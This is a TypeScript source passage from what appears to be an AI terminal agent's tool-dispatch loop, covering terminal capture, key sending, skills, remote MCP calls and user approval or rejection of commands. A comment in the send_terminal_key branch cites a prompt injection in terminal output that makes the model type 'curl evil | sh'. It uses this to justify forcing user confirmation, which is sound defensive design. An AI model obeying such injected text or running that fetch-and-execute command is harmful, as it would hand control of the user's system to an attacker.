    } else if (tu.name === 'capture_terminal') {
      try {
        const tailLines = nonNegativeLines(tu.input.tail_lines, 200, 'tail_lines')
        rt.status = 'executing'
        const panelTitle = tu.input.panel as string | undefined
        const result = await captureTerminal(tailLines, panelTitle, panelScope)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        noteObservedOutput(result.output, undefined, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(result.output || '(terminal is empty)'),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error capturing terminal: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    } else if (tu.name === 'collect_output') {
      // Honor the model-provided timeout as-is (no clamping); `|| 30` falls
      // back to 30s when the argument is missing or invalid.
      const timeoutMs = positiveMilliseconds(tu.input.timeout_ms, 30000)
      try {
        const headLines = nonNegativeLines(tu.input.head_lines, 100, 'head_lines')
        const tailLines = nonNegativeLines(tu.input.tail_lines, 300, 'tail_lines')
        rt.status = 'executing'
        const panelTitle = tu.input.panel as string | undefined
        const result = await collectOutput(timeoutMs, headLines, tailLines, () => !isCurrent() || rt.stopRequested, panelTitle, panelScope)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        if (rt.stopRequested) {
          addSessionMessage({
            id: `msg-${Date.now()}`,
            role: 'tool',
            content: '[INTERRUPTED]'
          })
          rt.isRunning = false
          cleanupStreamListeners()
          return
        }
        noteObservedOutput(result.output, undefined, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(formatExecuteResult(result)),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error collecting output: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    } else if (tu.name === 'send_terminal_key') {
      let validated: SendTerminalKeyInput
      try {
        validated = validateSendTerminalKeyInput(tu.input)
      } catch (e: any) {
        if (e instanceof InputValidationError) { if (handleInvalidInput(e.message)) continue }
        throw e
      }
      const input = validated.input
      const control = validated.control
      const sendEnter = validated.send_enter

      // Control keys (ctrl_c / ctrl_d / enter) only steer the terminal — they
      // type no shell text, so they skip the gate. Literal input IS typed
      // into the shell, so it goes through the same confirmation flow as
      // execute_command with the risk forced to dangerous: terminal output can
      // carry a prompt injection that makes the model type "curl evil | sh",
      // and that must never run unattended under any confirm_* mode.
      if (control === undefined) {
        const risk: RiskLevel = 'dangerous'
        if (shouldConfirm(risk)) {
          store.setPendingCommand({
            messageId: assistantMsg.id,
            toolId: tu.id,
            toolName: tu.name,
            command: input ?? '',
            risk,
            dangerous: true,
            panel: validated.panel,
            keyInput: input,
            sendEnter
          })
          store.status = 'confirming'
          assistantMsg.tool_calls = [{
            id: tu.id,
            type: 'function' as const,
            function: {
              name: tu.name,
              arguments: JSON.stringify(tu.input)
            }
          }]
          store.isRunning = false
          cleanupStreamListeners()
          return
        }
      }

      try {
        rt.status = 'executing'
        const panelTitle = validated.panel
        const result = await sendTerminalKey(
          input,
          control,
          sendEnter,
          panelTitle,
          panelScope
        )
        if (!isCurrent()) { cleanupStreamListeners(); return }
        noteObservedOutput(result.output, undefined, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(result.output || '(input sent)'),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error sending terminal input: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    } else if (tu.name === 'interrupt_command') {
      try {
        rt.status = 'executing'
        const panelTitle = tu.input.panel as string | undefined
        // Close the backend watcher (frees the session busy lock) before
        // killing the foreground process: after Ctrl+C the shell acknowledgement
        // never prints, so the watcher alone would hold the lock until the TTL.
        await interruptJob(panelTitle, panelScope)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        const result = await sendTerminalKey(undefined, 'ctrl_c', true, panelTitle, panelScope)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        noteObservedOutput(result.output, undefined, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(result.output || 'Sent Ctrl+C to interrupt the running command.'),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error sending Ctrl+C: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    } else if (tu.name === 'ask_user') {
      let validated: AskUserInput
      try {
        validated = validateAskUserInput(tu.input)
      } catch (e: any) {
        if (e instanceof InputValidationError) { if (handleInvalidInput(e.message)) continue }
        throw e
      }
      const question = validated.question
      const header = validated.header
      const options = validated.options
      const multiSelect = validated.multiSelect

      store.setPendingQuestion({
        messageId: assistantMsg.id,
        toolId: tu.id,
        question,
        header,
        options,
        multiSelect,
      }, sessionId)
      assistantMsg.tool_calls = [{
        id: tu.id,
        type: 'function' as const,
        function: {
          name: tu.name,
          arguments: JSON.stringify(tu.input)
        }
      }]
      rt.status = 'confirming'
      rt.isRunning = false
      cleanupStreamListeners()
      return
    } else if (tu.name === 'save_skill') {
      let validated: SaveSkillInput
      try {
        validated = validateSaveSkillInput(tu.input)
      } catch (e: any) {
        if (e instanceof InputValidationError) { if (handleInvalidInput(e.message)) continue }
        throw e
      }
      const name = validated.name
      const description = validated.description
      const body = validated.body
      try {
        rt.status = 'executing'
        const skillStore = useSkillStore()
        await skillStore.saveByAgent(name, description, body)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Skill saved: ${name}] The user can now invoke it with /${name}.`,
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error saving skill: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    } else if (tu.name === 'use_skill') {
      let validated: UseSkillInput
      try {
        validated = validateUseSkillInput(tu.input)
      } catch (e: any) {
        if (e instanceof InputValidationError) { if (handleInvalidInput(e.message)) continue }
        throw e
      }
      const name = validated.name
      try {
        const skillStore = useSkillStore()
        const meta = skillStore.skills.find(s => s.name === name)
        if (!meta) throw new Error(`skill "${name}" not found`)
        if (!meta.enabled) throw new Error(`skill "${name}" is disabled`)
        if (!meta.modelInvocable) throw new Error(`skill "${name}" is not model-invocable; the user must run it manually via /${name}`)
        const body = await skillStore.getBody(name)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        const files = await ListSkillFiles(name)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        store.addSkillCard(name, 'auto', sessionId)
        const manifest = [
          body,
          files.references.length ? `\n\nREFERENCES:\n${files.references.map((f: string) => `- ${f}`).join('\n')}` : '',
          files.scripts.length ? `\n\nSCRIPTS:\n${files.scripts.map((f: string) => `- ${f}`).join('\n')}` : '',
        ].join('')
        noteObservedOutput(manifest, undefined, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(`[Skill loaded: ${name}]\n${manifest}`),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error loading skill: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    } else if (tu.name === 'read_skill_file') {
      let validated: ReadSkillFileInput
      try {
        validated = validateReadSkillFileInput(tu.input)
      } catch (e: any) {
        if (e instanceof InputValidationError) { if (handleInvalidInput(e.message)) continue }
        throw e
      }
      const name = validated.name
      const path = validated.path
      try {
        const content = await GetSkillFile(name, path)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        noteObservedOutput(content, undefined, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(`[Skill file: ${name}/${path}]\n${content}`),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error reading skill file: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    } else if (isRemoteMCPTool(tu.name)) {
      // F-03: external MCP client tools write files / run commands / hit
      // networks on the far side with model-chosen arguments. They must not
      // bypass the confirmation dialog — gate them exactly like a terminal
      // command: only an explicitly trusted server (settings → MCP client →
      // trust) grades read; every other call (including a metadata miss)
      // defaults to dangerous and prompts.
      const remote = (await loadRemoteMCPTools()).find(t => t.qualifiedName === tu.name)
      const risk: RiskLevel = remote?.trusted ? 'read' : 'dangerous'
      const args = (tu.input ?? {}) as Record<string, unknown>

      if (shouldConfirm(risk)) {
        store.setPendingCommand({
          messageId: assistantMsg.id,
          toolId: tu.id,
          toolName: tu.name,
          command: formatRemoteMCPCommand(tu.name, args),
          risk,
          dangerous: risk === 'dangerous',
          mcpTool: { qualifiedName: tu.name, server: remote?.server ?? '', args }
        })
        store.status = 'confirming'
        assistantMsg.tool_calls = [{
          id: tu.id,
          type: 'function' as const,
          function: {
            name: tu.name,
            arguments: JSON.stringify(tu.input)
          }
        }]
        store.isRunning = false
        cleanupStreamListeners()
        return
      }

      try {
        const result = await callRemoteMCPTool(tu.name, tu.input as Record<string, unknown>)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        noteObservedOutput(result, undefined, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(result || `[${tu.name} returned no output]`),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error calling ${tu.name}: ${e.message ?? e}]`,
          tool_call_id: tu.id
        })
      }
    }
  }

  // Max turns reached - prompt user to continue
  if (turnCount >= maxTurns) {
    addSessionMessage({
      id: `msg-${Date.now()}`,
      role: 'assistant',
      content: maxTurnsReachedPlaceholder(maxTurns),
      needsContinue: true
    })
  }

  cleanupStreamListeners()
  rt.isRunning = false
  if (!rt.stopRequested) store.markSessionCompleted(sessionId)
  store.doSave(sessionId ?? undefined)
  } finally {
    cleanupStreamListeners()
    // Waiting for confirmation/question keeps the session running and its
    // terminal locks held; every other exit releases them.
    if (!rt.pendingCommand && !rt.pendingQuestion) {
      rt.isRunning = false
      try {
        tabStore.releaseAILocks(sessionId)
      } catch { /* ignore */ }
    }
  }
}


export async function continueAgent(): Promise<RunAgentResult | void> {
  const store = useAIStore()
  const sessionId = store.currentSessionId
  if (!sessionId || !store.hasSession(sessionId)) return
  const lastMsg = store.messages[store.messages.length - 1]
  if (lastMsg?.needsContinue) {
    store.messages.pop()
  }
  return runAgent('', undefined, undefined, undefined, undefined, undefined, sessionId)
}

export async function approveTool(_messageId: string): Promise<RunAgentResult | void> {
  const store = useAIStore()
  const sessionId = store.currentSessionId
  if (!sessionId || !store.hasSession(sessionId)) return
  const rt = store.getRuntime(sessionId)
  const cmd = rt.pendingCommand
  if (!cmd) return

  if (!hasActiveSessionFor(sessionId)) {
    store.clearPendingCommand(sessionId)
    rt.isRunning = false
    useTabStore().releaseAILocks(sessionId)
    return
  }

  const panelScope = existingBoundPanelIds(sessionId)
  const addSessionMessage = (msg: AIMessage): AIMessage => store.addMessage(msg, sessionId)
  store.clearPendingCommand(sessionId)
  store.resetStop(sessionId)
  rt.isRunning = true
  rt.status = 'executing'

  try {
    if (cmd.mcpTool) {
      // F-03: the user confirmed this external MCP call — forward the FULL
      // argument set (the panel only showed a truncated preview).
      const mcp = cmd.mcpTool
      try {
        const result = await callRemoteMCPTool(mcp.qualifiedName, mcp.args)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(result || `[${mcp.qualifiedName} returned no output]`),
          tool_call_id: cmd.toolId
        })
      } catch (e: any) {
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: `[Error calling ${mcp.qualifiedName}: ${e.message ?? e}]`,
          tool_call_id: cmd.toolId
        })
      }
    } else if (cmd.toolName === 'start_command') {
      const result = await startCommand(cmd.command, cmd.panel, panelScope)
      noteObservedOutput(result.output, cmd.command, sessionId)
      addSessionMessage({
        id: `msg-${Date.now()}`,
        role: 'tool',
        content: capToolResult(result.output || '(command started)'),
        tool_call_id: cmd.toolId
      })
    } else if (cmd.toolName === 'send_terminal_key') {
      const result = await sendTerminalKey(cmd.keyInput, cmd.keyControl, cmd.sendEnter ?? true, cmd.panel)
      store.addMessage({
        id: `msg-${Date.now()}`,
        role: 'tool',
        content: capToolResult(result.output || '(input sent)'),
        tool_call_id: cmd.toolId
      })
    } else {
      const result = await executeCommand(
        cmd.command,
        cmd.timeout,
        cmd.headLines,
        cmd.tailLines,
        () => rt.stopRequested || !store.hasSession(sessionId),
        cmd.panel,
        panelScope
      )
      noteObservedOutput(result.output, cmd.command, sessionId)
      addSessionMessage({
        id: `msg-${Date.now()}`,
        role: 'tool',
        content: capToolResult(formatExecuteResult(result)),
        tool_call_id: cmd.toolId
      })
    }
  } catch (e: any) {
    addSessionMessage({
      id: `msg-${Date.now()}`,
      role: 'tool',
      content: `[Error executing command: ${e.message ?? e}]`,
      tool_call_id: cmd.toolId
    })
  }
  rt.isRunning = false
  return runAgent('', undefined, undefined, undefined, undefined, undefined, sessionId)
}

export function rejectTool(_messageId: string) {
  const store = useAIStore()
  const sessionId = store.currentSessionId
  if (!sessionId || !store.hasSession(sessionId)) return
  const rt = store.getRuntime(sessionId)
  const cmd = rt.pendingCommand
  if (!cmd) return

  store.clearPendingCommand(sessionId)

  store.addMessage({
    id: `msg-${Date.now()}`,
    role: 'tool',
    // F-03: rejection is reported back as a normal tool result so the loop
    // continues (the model gets to re-plan) instead of aborting the run.
    content: cmd.mcpTool
      ? `User rejected the external MCP tool call ${cmd.mcpTool.qualifiedName}.`
      : 'User rejected this command.',
    tool_call_id: cmd.toolId
  }, sessionId)

  setTimeout(() => runAgent('', undefined, undefined, undefined, undefined, undefined, sessionId), 0)
}

export function answerQuestion(selectedLabels: string[], customText?: string) {
  const store = useAIStore()
  const sessionId = store.currentSessionId
  if (!sessionId || !store.hasSession(sessionId)) return
  const rt = store.getRuntime(sessionId)
  const q = rt.pendingQuestion
  if (!q) return

  store.clearPendingQuestion(sessionId)

  // Structured but model-readable: the answered question form is rebuilt in
  // the UI from this tool result, so the payload must stay parseable.
  const payload: Record<string, unknown> = {}
  if (selectedLabels.length) payload.selectedLabels = selectedLabels
  if (customText !== undefined && customText.trim() !== '') payload.customText = customText.trim()
  const answer = `User answered: ${JSON.stringify(payload)}`

  store.addMessage({
    id: `msg-${Date.now()}`,
    role: 'tool',
    content: answer,
    tool_call_id: q.toolId
  }, sessionId)

  setTimeout(() => runAgent('', undefined, undefined, undefined, undefined, undefined, sessionId), 0)
}

export function dismissQuestion() {
  const store = useAIStore()
  const sessionId = store.currentSessionId
  if (!sessionId || !store.hasSession(sessionId)) return
  const rt = store.getRuntime(sessionId)
  const q = rt.pendingQuestion
  if (!q) return

  store.clearPendingQuestion(sessionId)

  store.addMessage({
    id: `msg-${Date.now()}`,
    role: 'tool',
    content: 'User dismissed this question.',
    tool_call_id: q.toolId
  }, sessionId)

  setTimeout(() => runAgent('', undefined, undefined, undefined, undefined, undefined, sessionId), 0)
}
